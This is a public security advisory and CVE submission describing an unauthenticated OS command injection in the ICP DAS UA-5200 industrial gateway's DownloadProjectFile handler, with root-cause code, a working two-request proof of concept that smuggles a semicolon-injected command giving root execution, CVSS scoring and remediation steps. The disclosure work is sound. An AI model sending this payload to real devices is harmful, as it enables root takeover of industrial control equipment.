# [CVE-TBD] ICP DAS UA-5200 1.4.6.0 Unauthenticated OS Command Injection in DownloadProjectFile Handler

## VulDB Submission Fields

- Vendor: ICP DAS
- Product: UA-5200
- Version or Commit: 1.4.6.0
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/icpdas-ua-5200/04-downloadprojectfile-command-injection
- Description:

```
The DownloadProjectFile CGI handler of ICP DAS UA-5200 firmware v1.4.6.0 (UA-5231, OS image build 2025-06-27, tested) sets IPv4 = Parameter and builds TarFile = "Project_" + IPv4 + "_.tar", then executes execSync("cd /dev/shm; tar -c -f /dev/shm/" + TarFile + " File project cgi-bin") in /app/Web/Server/ArmAngstromInstructionSet.js. The ParameterArray value is concatenated into the shell command line without quoting, so a semicolon in the parameter terminates the tar invocation and executes an arbitrary shell command. The /CGI endpoint performs no authentication and the Node.js service runs as root. Reproduction: GET /CGI?RestApi=DownloadProjectFile&ParameterArray=x%3Bid%3E%2Fdev%2Fshm%2Fpoc%3B triggers the command and returns an execSync error that includes the executed command line, then GET /DownloadFile/poc returns "uid=0(root) gid=0(root) groups=0(root)". The same concatenation is present in the current v1.5.6.5 package, where the same request also executes id as root. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

The project export feature builds a tar archive of the device configuration. The archive file name is derived from the request parameter and the whole command line is passed to `execSync`. Because the parameter is not quoted, shell metacharacters are interpreted, and an unauthenticated request can execute arbitrary commands as root.

### Affected Product and Firmware

- Vendor: ICP DAS Co., Ltd.
- Product: UA-5200 series IIoT edge gateway (the tested unit reports UA-5231)
- Firmware: OS image v1.4.6.0, build date 2025-06-27, SHA-256 `8168db265090cd5e2a2fff0ffb8295c6e632ac15362b57b30d6f3bae158347d4`
- The handler is implemented in `/app/Web/Server/ArmAngstromInstructionSet.js`; the dispatcher is `/app/Web/app.js`.
- The same concatenation is present in the vendor's current v1.5.6.5 package (application files dated 2026-06-10, package SHA-256 `6dd62463e43994a9f83a224f5949239c16615465fe7de302c14c4cefc04cca35`), where the same request also executes `id` as root.

### Vulnerability Details and Root Cause

```js
// /app/Web/Server/ArmAngstromInstructionSet.js (v1.4.6.0)
ArmAngstromInstructionSet.prototype._DownloadProjectFile_ = function (Parameter) {
  ...
  IPv4 = Parameter;
  var TarFile = "Project_" + IPv4 + "_.tar";
  execSync("cd /dev/shm; tar -c -f /dev/shm/" + TarFile + " File project cgi-bin");
  ...
```

`Parameter` is the array produced by splitting the `ParameterArray` query value on `$`. JavaScript converts the array to a string when concatenated, so the attacker-controlled text becomes part of a `/bin/sh -c` command line. A `;` separates a new command, and the trailing text after the injected command is placed after another `;` or inside an invalid file name, so the attacker's command still runs. The `/CGI` route performs no authentication and the Node.js process runs as root.

### Vulnerable Component / Function / Call Chain

```
HTTP GET /CGI?RestApi=DownloadProjectFile&ParameterArray=<payload>
  -> app.js: app.get('/CGI', ...)                          (no authentication)
  -> CommandFunction["DownloadProjectFile"](ParameterArray)
  -> ArmAngstromInstructionSet._DownloadProjectFile_(Parameter)
  -> child_process.execSync('cd /dev/shm; tar -c -f /dev/shm/Project_' + Parameter + '_.tar ...')
  -> /bin/sh -c  ->  ';'  ->  arbitrary command as root
```

The same handler is also bound to the Socket.IO event `DownloadProjectFile`.

### Authentication Requirements and Attack Conditions

- No authentication is required on `/CGI`.
- The device's HTTP management port must be reachable.
- No special device state is needed. The handler writes only to `/dev/shm`.

### Proof of Concept and Reproduction

Step 1:

```
GET /CGI?RestApi=DownloadProjectFile&ParameterArray=x%3Bid%3E%2Fdev%2Fshm%2Fpoc%3B HTTP/1.1
Host: <host>
Connection: close
```

Expected response: an `execSync` error object (the handler catches the failed `tar` and returns the error) whose `cmd` field contains the injected command line, for example:

```
{"error":null,"cmd":"cd /dev/shm; tar -c -f /dev/shm/Project_x;id>/dev/shm/poc;_.tar File project cgi-bin",...}
```

Step 2:

```
GET /DownloadFile/poc HTTP/1.1
Host: <host>
Connection: close
```

Expected response body: `uid=0(root) gid=0(root) groups=0(root)`.

Normal-input control: `GET /CGI?RestApi=DownloadProjectFile&ParameterArray=1` returns `[true,["1"]]` and creates only the intended `Project_1_.tar` archive; no `/dev/shm/poc` file is created.

### Observed Results and Evidence

In an isolated rehosting of the vendor OS image, Step 1 returned the error object with the injected command line as `cmd`, and Step 2 returned exactly `uid=0(root) gid=0(root) groups=0(root)`. The same request against the v1.5.6.5 web application produced the same result. No authentication header or cookie was sent.

### Security Impact

Unauthenticated root command execution on the gateway, allowing full device compromise, reading or altering the configuration and project data, disabling the industrial runtime, and pivoting into the connected control network.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
- CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8)

### Related CVEs / Novelty Analysis

CVE-2026-84059 covers command injection in the `SetHostname` handler. This report is a separate handler (`DownloadProjectFile`), a separate command construction and a separate sink. Public advisories for the sibling UA-2200 model cover project import rather than the project export handler. No public advisory or code reference for `DownloadProjectFile` was found in CVE/NVD records or public code search.

### Suggested Remediation

- Do not interpolate request values into a shell command. Use `execFile('/bin/tar', ['-c','-f', path, ...])` or generate the archive with a library.
- Validate the parameter as an IP address or a short alphanumeric label.
- Require authentication on `/CGI` and Socket.IO command events.
- Run the web service as an unprivileged user.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested (CVE-TBD). This directory is the public advisory.
